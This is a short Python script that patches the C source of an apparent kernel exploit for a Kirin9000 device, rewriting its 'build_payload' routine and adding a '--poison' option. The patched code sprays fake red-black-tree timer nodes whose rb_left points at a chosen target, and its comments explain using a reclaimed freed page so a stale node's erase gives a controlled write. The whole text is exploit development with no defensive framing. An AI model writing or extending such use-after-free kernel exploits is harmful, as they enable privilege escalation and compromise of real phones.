p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

s = s.replace('''static void build_payload(unsigned char *buf, size_t len, uint64_t target)
{
    memset(buf, 0, len);
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t node = TIMER_NODE_OFF + (size_t)k * TIMER_STRIDE;
        size_t q = (node + 0x10) & (PAGE - 1);      /* rb_left within the 4K page */
        if (q + 8 <= len)
            memcpy(buf + q, &target, 8);
    }
}''',
'''static uint64_t g_poison;   /* non-zero: fill everything except the grid with it */

static void put64(unsigned char *buf, size_t len, size_t off, uint64_t v)
{
    if (off + 8 <= len)
        memcpy(buf + off, &v, 8);
}

static void build_payload(unsigned char *buf, size_t len, uint64_t target)
{
    if (g_poison) {
        /* Decisive experiment: any byte outside the node grid carries an
         * unmapped, non-canonical pointer.  If the kernel's stale node lands on
         * the grid we get our clean NULL write; if it lands anywhere else the
         * erase dereferences the poison and faults -- which proves the page was
         * ours even when the grid phase is wrong.  No fault at all means the
         * page was never reclaimed by this spray. */
        for (size_t o = 0; o + 8 <= len; o += 8)
            memcpy(buf + o, &g_poison, 8);
    } else {
        memset(buf, 0, len);
    }
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t node = TIMER_NODE_OFF + (size_t)k * TIMER_STRIDE;
        size_t off = node;                            /* slab-relative */
        put64(buf, len, off + 0x00, 0);                /* pc      */
        put64(buf, len, off + 0x08, 0);                /* rb_right */
        put64(buf, len, off + 0x10, target);           /* rb_left  */
    }
    /* A stale node can also sit at (slab offset) + 0x1000 relative to the page
     * we own, which is the same modulo the page: the grid above already covers
     * both halves because off+0x10 is taken modulo nothing -- we place at the
     * slab-relative offset, so build for the full 8 KiB when len is 8192. */
}''')

s = s.replace('''        else if (!strcmp(argv[i], "--skb-only"))
            cfg.skb_only = 1;''',
              '''        else if (!strcmp(argv[i], "--skb-only"))
            cfg.skb_only = 1;
        else if (!strcmp(argv[i], "--poison"))
            g_poison = 0xdead000000001000ULL;''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
